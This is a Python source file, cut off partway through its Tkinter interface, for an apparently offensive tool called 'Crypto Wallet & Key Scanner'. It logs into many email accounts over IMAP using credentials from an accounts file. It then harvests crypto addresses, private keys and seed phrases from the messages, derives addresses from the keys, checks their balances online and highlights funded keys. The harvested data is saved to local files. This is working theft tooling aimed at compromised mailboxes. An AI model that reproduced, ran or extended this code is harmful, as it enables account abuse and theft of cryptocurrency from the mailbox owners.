# =======================================================================
# Файл: crypto_wallet_scanner.py
# Назначение: IMAP сканер писем для поиска криптокошельков, приватных ключей, seed фраз
# Интерфейс: Tkinter с таблицей результатов
# =======================================================================

import tkinter as tk
from tkinter import filedialog, messagebox, scrolledtext, ttk
import threading
import time
import os
import shutil
import sqlite3
import json
import re
import imaplib
import email
from email.header import decode_header
from email.utils import parsedate_to_datetime
from datetime import date, timedelta, datetime
from pathlib import Path
from html import unescape
import platform
import subprocess
import hashlib
import base58
import ecdsa
import requests
from eth_account import Account

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

RESULTS_DIR = os.path.join(BASE_DIR, 'results')
os.makedirs(RESULTS_DIR, exist_ok=True)

FOUND_TXT = os.path.join(RESULTS_DIR, 'found_wallets.txt')
FOUND_JSON = os.path.join(RESULTS_DIR, 'found_wallets.json')
PRIVATE_KEYS_TXT = os.path.join(RESULTS_DIR, 'private_keys.txt')
PUBLIC_KEYS_TXT = os.path.join(RESULTS_DIR, 'public_keys.txt')
LOG_PATH = os.path.join(RESULTS_DIR, 'crypto_scanner.log')

BIP39_COMMON_WORDS = {
    'abandon', 'ability', 'able', 'about', 'above', 'absent', 'absorb', 'abstract', 'absurd', 'abuse',
    'access', 'accident', 'account', 'accuse', 'achieve', 'acid', 'acoustic', 'acquire', 'across', 'act',
    'action', 'actor', 'actress', 'actual', 'adapt', 'add', 'addict', 'address', 'adjust', 'admit',
    'adult', 'advance', 'advice', 'aerobic', 'affair', 'afford', 'afraid', 'again', 'age', 'agent',
    'agree', 'ahead', 'aim', 'air', 'airport', 'aisle', 'alarm', 'album', 'alcohol', 'alert',
    'alien', 'all', 'alley', 'allow', 'almost', 'alone', 'alpha', 'already', 'also', 'alter',
    'always', 'amateur', 'amazing', 'among', 'amount', 'amused', 'analyst', 'anchor', 'ancient', 'anger',
    'angle', 'angry', 'animal', 'ankle', 'announce', 'annual', 'another', 'answer', 'antenna', 'antique',
    'anxiety', 'any', 'apart', 'apology', 'appear', 'apple', 'approve', 'april', 'arch', 'arctic',
    'area', 'arena', 'argue', 'arm', 'armed', 'armor', 'army', 'around', 'arrange', 'arrest',
    'arrive', 'arrow', 'art', 'artefact', 'artist', 'artwork', 'ask', 'aspect', 'assault', 'asset',
    'assist', 'assume', 'asthma', 'athlete', 'atom', 'attack', 'attend', 'attitude', 'attract', 'auction',
    'audit', 'august', 'aunt', 'author', 'auto', 'autumn', 'average', 'avocado', 'avoid', 'awake',
    'aware', 'away', 'awesome', 'awful', 'awkward', 'axis', 'baby', 'bachelor', 'bacon', 'badge',
    'wallet', 'walnut', 'want', 'warfare', 'warm', 'warrior', 'wash', 'wasp', 'waste', 'water',
    'wave', 'way', 'wealth', 'weapon', 'wear', 'weasel', 'weather', 'web', 'wedding', 'weekend',
    'weird', 'welcome', 'west', 'wet', 'whale', 'what', 'wheat', 'wheel', 'when', 'where',
    'whip', 'whisper', 'wide', 'width', 'wife', 'wild', 'will', 'win', 'window', 'wine',
    'wing', 'wink', 'winner', 'winter', 'wire', 'wisdom', 'wise', 'wish', 'witness', 'wolf',
    'woman', 'wonder', 'wood', 'wool', 'word', 'work', 'world', 'worry', 'worth', 'wrap',
    'wreck', 'wrestle', 'wrist', 'write', 'wrong', 'yard', 'year', 'yellow', 'you', 'young',
    'youth', 'zebra', 'zero', 'zone', 'zoo'
}

CURRENCY_MNEMONIC_HINTS = {
    'BTC': ['bitcoin', 'btc', 'satoshi', 'blockchain'],
    'ETH': ['ethereum', 'eth', 'ether', 'erc20', 'vitalik'],
    'TRX': ['tron', 'trx', 'trc20', 'justin'],
    'LTC': ['litecoin', 'ltc'],
    'BCH': ['bitcoin cash', 'bch'],
    'XRP': ['ripple', 'xrp'],
    'XLM': ['stellar', 'xlm', 'lumen'],
    'DOGE': ['dogecoin', 'doge'],
    'SOL': ['solana', 'sol'],
    'USDT': ['tether', 'usdt'],
    'BNB': ['binance', 'bnb', 'bep20'],
}

def validate_bitcoin_wif(wif_key):
    try:
        decoded = base58.b58decode(wif_key)
        if len(decoded) not in [37, 38]:
            return False, None
        
        checksum = decoded[-4:]
        payload = decoded[:-4]
        
        hash_result = hashlib.sha256(hashlib.sha256(payload).digest()).digest()
        if hash_result[:4] != checksum:
            return False, None
        
        if payload[0] != 0x80:
            return False, None
        
        private_key = payload[1:]
        if len(private_key) == 33:
            private_key = private_key[:-1]
        
        sk = ecdsa.SigningKey.from_string(private_key, curve=ecdsa.SECP256k1)
        vk = sk.get_verifying_key()
        public_key = b'\x04' + vk.to_string()
        
        sha256_hash = hashlib.sha256(public_key).digest()
        ripemd160_hash = hashlib.new('ripemd160', sha256_hash).digest()
        
        versioned_payload = b'\x00' + ripemd160_hash
        checksum_addr = hashlib.sha256(hashlib.sha256(versioned_payload).digest()).digest()[:4]
        
        address = base58.b58encode(versioned_payload + checksum_addr).decode('ascii')
        
        return True, address
    except Exception:
        return False, None

def validate_ethereum_private_key(hex_key):
    try:
        if hex_key.startswith('0x'):
            hex_key = hex_key[2:]
        
        if len(hex_key) != 64:
            return False, None
        
        int(hex_key, 16)
        
        private_key_bytes = bytes.fromhex(hex_key)
        
        account = Account.from_key(private_key_bytes)
        address = account.address
        
        return True, address
    except Exception:
        return False, None

def check_balance_btc(address):
    try:
        response = requests.get(
            f'https://blockchain.info/q/addressbalance/{address}',
            timeout=5
        )
        if response.status_code == 200:
            balance_satoshi = int(response.text)
            balance_btc = balance_satoshi / 100000000
            return balance_btc
        return None
    except Exception:
        return None

def check_balance_eth(address, api_key=''):
    try:
        url = f'https://api.etherscan.io/api?module=account&action=balance&address={address}&tag=latest'
        if api_key:
            url += f'&apikey={api_key}'
        
        response = requests.get(url, timeout=5)
        if response.status_code == 200:
            data = response.json()
            if data.get('status') == '1':
                balance_wei = int(data.get('result', 0))
                balance_eth = balance_wei / 1000000000000000000
                return balance_eth
            else:
                log_to_file(f"Ошибка Etherscan API: {data.get('message', 'Unknown error')} - возможно нужен API ключ")
        return None
    except Exception as e:
        log_to_file(f"Ошибка проверки баланса ETH: {e}")
        return None

def log_to_file(message):
    try:
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        with open(LOG_PATH, 'a', encoding='utf-8') as f:
            f.write(f"[{timestamp}] {message}\n")
    except Exception:
        pass

def _infer_imap_host(login: str) -> str:
    try:
        dom = (login.split('@', 1)[1] or '').lower() if '@' in login else ''
    except Exception:
        dom = ''
    mapping = {
        'gmail.com': 'imap.gmail.com',
        'googlemail.com': 'imap.gmail.com',
        'outlook.com': 'outlook.office365.com',
        'hotmail.com': 'outlook.office365.com',
        'live.com': 'outlook.office365.com',
        'office365.com': 'outlook.office365.com',
        'yahoo.com': 'imap.mail.yahoo.com',
        'mail.ru': 'imap.mail.ru',
        'inbox.ru': 'imap.mail.ru',
        'bk.ru': 'imap.mail.ru',
        'list.ru': 'imap.mail.ru',
        'yandex.ru': 'imap.yandex.com',
        'yandex.com': 'imap.yandex.com',
        'proton.me': 'mail.proton.me',
        'protonmail.com': 'mail.protonmail.com',
        't-online.de': 'imap.t-online.de',
        'rambler.ru': 'imap.rambler.ru',
    }
    return mapping.get(dom, f"imap.{dom}" if dom else 'imap.gmail.com')

def decode_mime_header(header):
    if not header:
        return ""
    decoded_parts = decode_header(header)
    parts = []
    for part, encoding in decoded_parts:
        if isinstance(part, bytes):
            try:
                parts.append(part.decode(encoding or 'utf-8', errors='replace'))
            except Exception:
                parts.append(part.decode('latin-1', errors='replace'))
        else:
            parts.append(part)
    return ''.join(parts).strip()

def get_email_body(msg):
    body_text = ''
    body_html = ''
    if msg.is_multipart():
        for part in msg.walk():
            ctype = part.get_content_type()
            cdisp = str(part.get('Content-Disposition'))
            if 'attachment' in (cdisp or '').lower():
                continue
            try:
                payload = part.get_payload(decode=True)
                if payload:
                    charset = part.get_content_charset() or 'utf-8'
                    decoded = payload.decode(charset, errors='replace')
                    if ctype == 'text/plain':
                        body_text += decoded
                    elif ctype == 'text/html':
                        body_html += decoded
            except Exception:
                continue
    else:
        try:
            payload = msg.get_payload(decode=True)
            if payload:
                charset = msg.get_content_charset() or 'utf-8'
                body_text = payload.decode(charset, errors='replace')
        except Exception:
            pass
    return body_text, body_html

def html_to_text(html: str) -> str:
    try:
        txt = re.sub(r"<\s*br\s*/?\s*>", "\n", html, flags=re.IGNORECASE)
        txt = re.sub(r"<[^>]+>", " ", txt)
        txt = unescape(txt)
        txt = re.sub(r"\s+", " ", txt)
        return txt.strip()
    except Exception:
        return html

def parse_headers_and_body(raw_bytes):
    try:
        msg = email.message_from_bytes(raw_bytes)
        subject = decode_mime_header(msg.get('Subject'))
        from_ = decode_mime_header(msg.get('From'))
        to_ = decode_mime_header(msg.get('To'))
        date_str = msg.get('Date')
        date_fmt = 'Неизвестно'
        if date_str:
            try:
                date_dt = parsedate_to_datetime(date_str)
                date_fmt = date_dt.strftime('%Y-%m-%d %H:%M:%S')
            except Exception:
                pass
        body_text, body_html = get_email_body(msg)
        if not body_text and body_html:
            body_text = html_to_text(body_html)
        return {
            'Subject': subject,
            'From': from_,
            'To': to_,
            'Date': date_fmt,
            'Body_Text': body_text,
            'Body_HTML': body_html,
        }
    except Exception as e:
        return {'Error': f'parse error: {e}'}

CRYPTO_ADDRESS_PATTERNS = [
    ("BTC", re.compile(r"\b[13][a-km-zA-HJ-NP-Z1-9]{25,40}\b")),
    ("BTC", re.compile(r"\bbc1[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{25,60}\b", re.IGNORECASE)),
    ("ETH", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("TRX", re.compile(r"\bT[a-zA-Z0-9]{33}\b")),
    ("LTC", re.compile(r"\bL[a-zA-Z0-9]{26,33}\b")),
    ("BCH", re.compile(r"\b(bitcoincash:)?[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{42}\b", re.IGNORECASE)),
    ("XRP", re.compile(r"\br[1-9A-HJ-NP-Za-km-z]{24,34}\b")),
    ("XLM", re.compile(r"\bG[A-Z2-7]{55}\b")),
    ("DOGE", re.compile(r"\bD{1}[5-9A-HJ-NP-U]{1}[1-9A-HJ-NP-Za-km-z]{32}\b")),
    ("SOL", re.compile(r"\b[1-9A-HJ-NP-Za-km-z]{32,44}\b")),
]

PRIVATE_KEY_PATTERNS = [
    ("BTC_WIF", re.compile(r"\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b")),
    ("ETH_PRIV", re.compile(r"\b0x[a-fA-F0-9]{64}\b")),
]

PUBLIC_KEY_PATTERNS = [
    ("PUB_COMPRESSED", re.compile(r"\b(02|03)[a-fA-F0-9]{64}\b")),
    ("PUB_UNCOMPRESSED", re.compile(r"\b04[a-fA-F0-9]{128}\b")),
]

SEED_PHRASE_PATTERN = re.compile(
    r"\b([a-z]{3,8}\s+){11}[a-z]{3,8}\b|\b([a-z]{3,8}\s+){23}[a-z]{3,8}\b",
    re.IGNORECASE
)

CONTEXT_HINTS = re.compile(
    r"\b(WALLET|ADDRESS|DEPOSIT|WITHDRAW|CHAIN|NETWORK|CRYPTO|BTC|ETH|TRX|USDT|"
    r"BEP20|ERC20|TRC20|BINANCE|EXCHANGE|TRANSFER|PAYMENT|PRIVATE|KEY|SEED|"
    r"PHRASE|MNEMONIC|RECOVERY|КОШЕЛЕК|АДРЕС|КЛЮЧ|ФРАЗА)\b", 
    re.IGNORECASE
)

def validate_seed_phrase(phrase):
    words = phrase.lower().split()
    if len(words) not in [12, 24]:
        return False
    valid_words = sum(1 for w in words if w in BIP39_COMMON_WORDS)
    return valid_words >= len(words) * 0.8

def extract_crypto_data(subject, body_text, check_balance=False, etherscan_api_key=''):
    blob = '\n'.join([s for s in [subject or '', body_text or ''] if s])
    if not blob:
        return []
    
    found = []
    has_context = bool(CONTEXT_HINTS.search(blob))
    
    for currency, pat in CRYPTO_ADDRESS_PATTERNS:
        for m in pat.finditer(blob):
            addr = m.group(0)
            found.append({
                'Currency': currency,
                'Wallet_Name': '',
                'Address': addr,
                'Private_Key': '',
                'Public_Key': '',
                'Seed_Phrase': '',
                'Confidence': 'high' if has_context else 'medium',
            })
    
    for key_type, pat in PRIVATE_KEY_PATTERNS:
        for m in pat.finditer(blob):
            key = m.group(0)
            
            is_valid = False
            derived_address = None
            currency = 'UNKNOWN'
            
            if key_type == 'BTC_WIF':
                is_valid, derived_address = validate_bitcoin_wif(key)
                if is_valid:
                    currency = 'BTC'
            elif key_type == 'ETH_PRIV' or (len(key) == 64 and not key.startswith('0x')):
                is_valid, derived_address = validate_ethereum_private_key(key)
                if is_valid:
                    currency = 'ETH'
            elif key_type == 'HEX_KEY':
                is_valid_eth, addr_eth = validate_ethereum_private_key(key)
                if is_valid_eth:
                    is_valid = True
                    derived_address = addr_eth
                    currency = 'ETH'
            
            if is_valid and derived_address:
                balance = None
                skip_due_to_balance = False
                
                if check_balance:
                    log_to_file(f"Проверка баланса для {currency} адреса {derived_address}")
                    if currency == 'BTC':
                        balance = check_balance_btc(derived_address)
                    elif currency == 'ETH':
                        balance = check_balance_eth(derived_address, api_key=etherscan_api_key)
                    
                    if balance is not None and balance == 0:
                        log_to_file(f"Пропущен ключ с нулевым балансом: {derived_address}")
                        skip_due_to_balance = True
                    elif balance is not None:
                        log_to_file(f"НАЙДЕН КЛЮЧ С БАЛАНСОМ! {currency}: {balance} на адресе {derived_address}")
                
                if not skip_due_to_balance:
                    wallet_name = f'Derived: {derived_address}'
                    if balance is not None:
                        wallet_name += f' [Баланс: {balance} {currency}]'
                    
                    log_to_file(f"Валидный приватный ключ {currency}: {key[:10]}... -> адрес: {derived_address}")
                    found.append({
                        'Currency': currency,
                        'Wallet_Name': wallet_name,
                        'Address': derived_address,
                        'Private_Key': key,
                        'Public_Key': '',
                        'Seed_Phrase': '',
                        'Confidence': 'validated',
                    })
            else:
                log_to_file(f"Отклонён невалидный hex как приватный ключ: {key[:20]}...")
    
    for key_type, pat in PUBLIC_KEY_PATTERNS:
        for m in pat.finditer(blob):
            key = m.group(0)
            found.append({
                'Currency': 'CRYPTO',
                'Wallet_Name': '',
                'Address': '',
                'Private_Key': '',
                'Public_Key': key,
                'Seed_Phrase': '',
                'Confidence': 'medium',
            })
    
    for m in SEED_PHRASE_PATTERN.finditer(blob):
        phrase = m.group(0).strip()
        word_count = len(phrase.split())
        if word_count in [12, 24] and validate_seed_phrase(phrase):
            currency_guess = 'CRYPTO'
            blob_lower = blob.lower()
            for curr, hints in CURRENCY_MNEMONIC_HINTS.items():
                if any(hint in blob_lower for hint in hints):
                    currency_guess = curr
                    break
            
            found.append({
                'Currency': currency_guess,
                'Wallet_Name': f'{word_count}-word seed',
                'Address': '',
                'Private_Key': '',
                'Public_Key': '',
                'Seed_Phrase': phrase,
                'Confidence': 'high',
            })
    
    uniq = []
    seen = set()
    for r in found:
        k = (r['Currency'], r['Address'], r['Private_Key'], r['Public_Key'], r['Seed_Phrase'])
        if k in seen:
            continue
        seen.add(k)
        uniq.append(r)
    
    return uniq

def append_wallet_records(records):
    if not records:
        return
    try:
        with open(FOUND_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                line = f"[{r['Account']}] {r['From']} → {r['Subject']} → {r['Currency']}: "
                if r.get('Address'):
                    line += f"Адрес: {r['Address']} "
                if r.get('Private_Key'):
                    line += f"Приватный ключ: {r['Private_Key']} "
                if r.get('Public_Key'):
                    line += f"Публичный ключ: {r['Public_Key']} "
                if r.get('Seed_Phrase'):
                    line += f"Seed фраза: {r['Seed_Phrase']} "
                f.write(line.strip() + '\n')
    except Exception:
        pass
    
    try:
        private_keys = set()
        public_keys = set()
        
        if os.path.exists(PRIVATE_KEYS_TXT):
            with open(PRIVATE_KEYS_TXT, 'r', encoding='utf-8') as f:
                private_keys = set(line.strip() for line in f if line.strip())
        
        if os.path.exists(PUBLIC_KEYS_TXT):
            with open(PUBLIC_KEYS_TXT, 'r', encoding='utf-8') as f:
                public_keys = set(line.strip() for line in f if line.strip())
        
        with open(PRIVATE_KEYS_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                priv_key = r.get('Private_Key', '').strip()
                if priv_key and priv_key not in private_keys:
                    f.write(priv_key + '\n')
                    private_keys.add(priv_key)
        
        with open(PUBLIC_KEYS_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                pub_key = r.get('Public_Key', '').strip()
                if pub_key and pub_key not in public_keys:
                    f.write(pub_key + '\n')
                    public_keys.add(pub_key)
    except Exception:
        pass
    
    try:
        data = []
        if os.path.exists(FOUND_JSON):
            with open(FOUND_JSON, 'r', encoding='utf-8') as jf:
                try:
                    data = json.load(jf) or []
                except Exception:
                    data = []
        data.extend(records)
        with open(FOUND_JSON, 'w', encoding='utf-8') as jf:
            json.dump(data, jf, ensure_ascii=False, indent=2)
    except Exception:
        pass

class CryptoIMAPScanner:
    def __init__(self, ui_logger, ui_stats_upd=None, ui_account_progress=None, 
                 ui_folder_stats_upd=None, ui_global_progress_upd=None, ui_add_result=None):
        self.ui_logger = ui_logger
        self.ui_stats_upd = ui_stats_upd
        self.ui_account_progress = ui_account_progress
        self.ui_folder_stats_upd = ui_folder_stats_upd
        self.ui_global_progress_upd = ui_global_progress_upd
        self.ui_add_result = ui_add_result
        self.is_running = False
        self.metrics = {
            'total_accounts': 0,
            'accounts_loaded': 0,
            'accounts_processed': 0,
            'emails_checked': 0,
            'found_addresses': 0,
            'found_private_keys': 0,
            'found_public_keys': 0,
            'found_seed_phrases': 0,
        }
        self._cache_conn = None
        self._init_cache()

    def stop(self):
        self.is_running = False
        log_to_file("Остановка сканирования по запросу пользователя")

    def _log(self, text, color=None):
        if callable(self.ui_logger):
            self.ui_logger(text, color=color)
        log_to_file(text)

    def _init_cache(self):
        try:
            db_path = os.path.join(BASE_DIR, 'email_cache.db')
            self._cache_conn = sqlite3.connect(db_path, check_same_thread=False)
            cur = self._cache_conn.cursor()
            cur.execute('CREATE TABLE IF NOT EXISTS processed (account TEXT, folder TEXT, uid TEXT, PRIMARY KEY(account, folder, uid))')
            self._cache_conn.commit()
            log_to_file("База данных кэша инициализирована")
        except Exception as e:
            self._cache_conn = None
            log_to_file(f"Ошибка инициализации БД: {e}")

    def _is_processed(self, account, folder, uid_str):
        if not self._cache_conn:
            return False
        try:
            cur = self._cache_conn.cursor()
            cur.execute('SELECT 1 FROM processed WHERE account=? AND folder=? AND uid=?', 
                       (account, folder, uid_str))
            return cur.fetchone() is not None
        except Exception:
            return False

    def _mark_processed(self, account, folder, uid_str):
        if not self._cache_conn:
            return
        try:
            cur = self._cache_conn.cursor()
            cur.execute('INSERT OR IGNORE INTO processed (account, folder, uid) VALUES (?, ?, ?)', 
                       (account, folder, uid_str))
            self._cache_conn.commit()
        except Exception:
            pass

    def build_imap_query(self, keywords, days_ago, days_mode='since'):
        if days_ago and days_ago > 0:
            if days_mode == 'since':
                since_date = (date.today() - timedelta(days=int(days_ago))).strftime('%d-%b-%Y')
                query = f'(SINCE {since_date})'
                log_to_file(f"Запрос IMAP: письма за последние {days_ago} дней (с {since_date})")
            elif days_mode == 'before':
                before_date = (date.today() - timedelta(days=int(days_ago))).strftime('%d-%b-%Y')
                query = f'(BEFORE {before_date})'
                log_to_file(f"Запрос IMAP: письма до {days_ago} дней назад (до {before_date})")
            else:
                query = 'ALL'
        else:
            query = 'ALL'
            log_to_file("Запрос IMAP: все письма")
        return query

    def _try_search_any(self, mail, query_str):
        try:
            st, dat = mail.uid('search', None, query_str)
            if st == 'OK':
                log_to_file(f"Поиск по UID успешен")
                return dat, True
        except Exception as e:
            log_to_file(f"Ошибка поиска по UID: {e}")
        try:
            st, dat = mail.search(None, query_str)
            if st == 'OK':
                log_to_file(f"Поиск по ID успешен")
                return dat, False
        except Exception as e:
            log_to_file(f"Ошибка поиска по ID: {e}")
        try:
            st, dat = mail.search(None, 'ALL')
            if st == 'OK':
                log_to_file(f"Поиск ALL успешен")
                return dat, False
        except Exception as e:
            log_to_file(f"Ошибка поиска ALL: {e}")
        return [b''], False

    def _select_folder_safely(self, mail, folder_name):
        candidates = [folder_name, folder_name.lower(), folder_name.upper(), folder_name.title()]
        for name in candidates:
            try:
                st, _ = mail.select(name)
                if st == 'OK':
                    log_to_file(f"Папка '{name}' выбрана успешно")
                    return True, name
            except Exception:
                continue
        log_to_file(f"Не удалось выбрать папку '{folder_name}'")
        return False, folder_name

    def _process_message(self, mail, uid, use_uid, account, folder, keywords, check_balance=False, etherscan_api_key=''):
        if not self.is_running:
            return None

        uid_str = uid.decode('utf-8') if isinstance(uid, bytes) else str(uid)

        if self._is_processed(account, folder, uid_str):
            return None

        try:
            if use_uid:
                st, msg_data = mail.uid('fetch', uid, '(RFC822)')
            else:
                st, msg_data = mail.fetch(uid, '(RFC822)')

            if st != 'OK' or not msg_data or not msg_data[0]:
                return None

            if isinstance(msg_data[0], tuple) and len(msg_data[0]) > 1:
                raw_email = msg_data[0][1]
            else:
                raw_email = msg_data[0]

            if not raw_email:
                return None

            parsed = parse_headers_and_body(raw_email)
            if 'Error' in parsed:
                return None

            subject = parsed.get('Subject', '')
            body_text = parsed.get('Body_Text', '')

            self.metrics['emails_checked'] += 1

            crypto_data = extract_crypto_data(subject, body_text, check_balance=check_balance, etherscan_api_key=etherscan_api_key)
            if not crypto_data:
                return None

            log_to_file(f"Найдены криптоданные в письме от {parsed.get('From', '')} (тема: {subject[:50]})")

            result = {
                'Account': account,
                'Folder': folder,
                'UID': uid_str,
                'Date': parsed.get('Date', ''),
                'From': parsed.get('From', ''),
                'To': parsed.get('To', ''),
                'Subject': subject,
                'CryptoData': crypto_data
            }

            self._mark_processed(account, folder, uid_str)
            return result

        except Exception as e:
            self._log(f"Ошибка обработки письма: {e}", 'red')
            log_to_file(f"Ошибка обработки письма UID {uid_str}: {e}")
            return None

    def scan_accounts(self, accounts, days_ago=0, keywords=None, folders=None, max_emails=None, 
                     from_start=False, days_mode='since', check_balance=False, etherscan_api_key=''):
        self.is_running = True
        total_accounts = len(accounts)
        self.metrics['total_accounts'] = total_accounts
        self.metrics['accounts_loaded'] = total_accounts
        processed_accounts = 0
        found_total = 0

        log_to_file(f"===== НАЧАЛО СКАНИРОВАНИЯ =====")
        log_to_file(f"Всего аккаунтов: {total_accounts}")
        log_to_file(f"Дней: {days_ago}, Режим: {days_mode}, Макс писем: {max_emails}, С начала: {from_start}")
        
        self._log(f"Начинаем сканирование {total_accounts} аккаунтов...")

        if self.ui_stats_upd:
            self.ui_stats_upd(self.metrics)

        for account in accounts:
            if not self.is_running:
                log_to_file("Сканирование остановлено пользователем")
                break

            login = account.get('login', '')
            password = account.get('password', '')
            host = account.get('host') or _infer_imap_host(login)

            log_to_file(f"----- Аккаунт: {login} @ {host} -----")
            self._log(f"Подключение к {login} @ {host}...")

            try:
                mail = imaplib.IMAP4_SSL(host, timeout=30)
                mail.login(login, password)
                log_to_file(f"Успешное подключение к {login}")

                target_folders = [f.strip() for f in (folders or ['INBOX']) if f.strip()]
                if not target_folders:
                    target_folders = ['INBOX']

                for folder in target_folders:
                    if not self.is_running:
                        break

                    log_to_file(f"  Обработка папки: {folder}")
                    self._log(f"  Папка: {folder}")

                    try:
                        ok, actual_folder = self._select_folder_safely(mail, folder)
                        if not ok:
                            self._log(f"  Не удалось выбрать папку: {folder}", 'red')
                            continue

                        status, count_data = mail.select(actual_folder, readonly=True)
                        if status != 'OK' or not count_data or not count_data[0]:
                            continue

                        total_msgs = int(count_data[0])
                        log_to_file(f"  Всего писем в папке: {total_msgs}")
                        self._log(f"  Всего писем: {total_msgs}")

                        query = self.build_imap_query(keywords, days_ago, days_mode)
                        data, use_uid = self._try_search_any(mail, query)

                        if not data or not data[0]:
                            log_to_file(f"  Нет писем для обработки")
                            continue

                        uids = data[0].split()
                        
                        if max_emails and len(uids) > max_emails:
                            if from_start:
                                uids = uids[:max_emails]
                                log_to_file(f"  Ограничение: первые {max_emails} писем")
                            else:
                                uids = uids[-max_emails:]
                                log_to_file(f"  Ограничение: последние {max_emails} писем")

                        total = len(uids)
                        log_to_file(f"  Писем для обработки: {total}")
                        self._log(f"  Найдено писем для обработки: {total}")

                        processed = 0

                        for uid in uids:
                            if not self.is_running:
                                break

                            processed += 1
                            progress = (processed / total) * 100
                            if self.ui_account_progress:
                                self.ui_account_progress(progress)

                            result = self._process_message(mail, uid, use_uid, login, actual_folder, keywords, check_balance=check_balance, etherscan_api_key=etherscan_api_key)

                            if result and 'CryptoData' in result:
                                for crypto_item in result['CryptoData']:
                                    found_total += 1
                                    
                                    if crypto_item.get('Address'):
                                        self.metrics['found_addresses'] += 1
                                    if crypto_item.get('Private_Key'):
                                        self.metrics['found_private_keys'] += 1
                                    if crypto_item.get('Public_Key'):
                                        self.metrics['found_public_keys'] += 1
                                    if crypto_item.get('Seed_Phrase'):
                                        self.metrics['found_seed_phrases'] += 1
                                    
                                    if self.ui_add_result:
                                        self.ui_add_result({
                                            'Account': login,
                                            'Folder': actual_folder,
                                            'Date': result['Date'],
                                            'From': result['From'],
                                            'Subject': result['Subject'],
                                            'Currency': crypto_item.get('Currency', ''),
                                            'Wallet_Name': crypto_item.get('Wallet_Name', ''),
                                            'Address': crypto_item.get('Address', ''),
                                            'Private_Key': crypto_item.get('Private_Key', ''),
                                            'Public_Key': crypto_item.get('Public_Key', ''),
                                            'Seed_Phrase': crypto_item.get('Seed_Phrase', ''),
                                        })

                                records = []
                                for crypto_item in result['CryptoData']:
                                    record = {
                                        'Account': login,
                                        'Folder': actual_folder,
                                        'UID': result['UID'],
                                        'Date': result['Date'],
                                        'From': result['From'],
                                        'To': result['To'],
                                        'Subject': result['Subject'],
                                        'Currency': crypto_item.get('Currency', ''),
                                        'Wallet_Name': crypto_item.get('Wallet_Name', ''),
                                        'Address': crypto_item.get('Address', ''),
                                        'Private_Key': crypto_item.get('Private_Key', ''),
                                        'Public_Key': crypto_item.get('Public_Key', ''),
                                        'Seed_Phrase': crypto_item.get('Seed_Phrase', ''),
                                    }
                                    records.append(record)
                                
                                append_wallet_records(records)

                            if self.ui_stats_upd:
                                self.metrics['accounts_processed'] = processed_accounts
                                self.ui_stats_upd(self.metrics)

                    except Exception as e:
                        error_msg = f"  Ошибка при обработке папки {folder}: {e}"
                        self._log(error_msg, 'red')
                        log_to_file(error_msg)

                mail.logout()
                processed_accounts += 1
                self.metrics['accounts_processed'] = processed_accounts
                log_to_file(f"Аккаунт {login} обработан. Итого обработано: {processed_accounts}/{total_accounts}")

            except Exception as e:
                error_msg = f"Ошибка подключения к {login}: {e}"
                self._log(error_msg, 'red')
                log_to_file(error_msg)
                processed_accounts += 1
                self.metrics['accounts_processed'] = processed_accounts

            if self.ui_stats_upd:
                self.ui_stats_upd(self.metrics)

        log_msg = f"===== СКАНИРОВАНИЕ ЗАВЕРШЕНО ====="
        log_to_file(log_msg)
        log_to_file(f"Обработано аккаунтов: {processed_accounts}/{total_accounts}")
        log_to_file(f"Проверено писем: {self.metrics['emails_checked']}")
        log_to_file(f"Найдено адресов: {self.metrics['found_addresses']}")
        log_to_file(f"Найдено приватных ключей: {self.metrics['found_private_keys']}")
        log_to_file(f"Найдено публичных ключей: {self.metrics['found_public_keys']}")
        log_to_file(f"Найдено seed-фраз: {self.metrics['found_seed_phrases']}")
        
        self._log(f"Сканирование завершено. Найдено всего: {found_total}", 'green')
        return found_total


class App:
    def __init__(self, root):
        self.root = root
        self.root.title("Crypto Wallet & Key Scanner v2.0")
        self.root.geometry("1400x800")
        
        self.scanner = CryptoIMAPScanner(
            ui_logger=self._log,
            ui_stats_upd=self._update_stats,
            ui_account_progress=self._update_account_progress,
            ui_folder_stats_upd=self._update_folder_stats,
            ui_global_progress_upd=self._update_global_progress,
            ui_add_result=self._add_result_to_table
        )
        
        self._create_ui()
        
    def _create_ui(self):
        top_frame = ttk.Frame(self.root)
        top_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(top_frame, text="Файл аккаунтов:").grid(row=0, column=0, sticky=tk.W, padx=5)
        self.accounts_file_var = tk.StringVar()
        ttk.Entry(top_frame, textvariable=self.accounts_file_var, width=40).grid(row=0, column=1, padx=5)
        ttk.Button(top_frame, text="Выбрать", command=self._select_accounts_file).grid(row=0, column=2, padx=5)
        
        ttk.Label(top_frame, text="Дней назад:").grid(row=1, column=0, sticky=tk.W, padx=5)
        self.days_var = tk.IntVar(value=0)
        ttk.Entry(top_frame, textvariable=self.days_var, width=10).grid(row=1, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Режим дней:").grid(row=1, column=2, sticky=tk.W, padx=5)
        self.days_mode_var = tk.StringVar(value='since')
        ttk.Radiobutton(top_frame, text="Последние дни", variable=self.days_mode_var, value='since').grid(row=1, column=3, sticky=tk.W, padx=5)
        ttk.Radiobutton(top_frame, text="Первые дни", variable=self.days_mode_var, value='before').grid(row=1, column=4, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Макс. писем:").grid(row=2, column=0, sticky=tk.W, padx=5)
        self.max_emails_var = tk.IntVar(value=0)
        ttk.Entry(top_frame, textvariable=self.max_emails_var, width=10).grid(row=2, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Порядок:").grid(row=2, column=2, sticky=tk.W, padx=5)
        self.from_start_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(top_frame, text="С начала (иначе с конца)", variable=self.from_start_var).grid(row=2, column=3, columnspan=2, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Папки (через запятую):").grid(row=3, column=0, sticky=tk.W, padx=5)
        self.folders_var = tk.StringVar(value="INBOX")
        ttk.Entry(top_frame, textvariable=self.folders_var, width=40).grid(row=3, column=1, columnspan=3, padx=5, sticky=tk.EW)
        
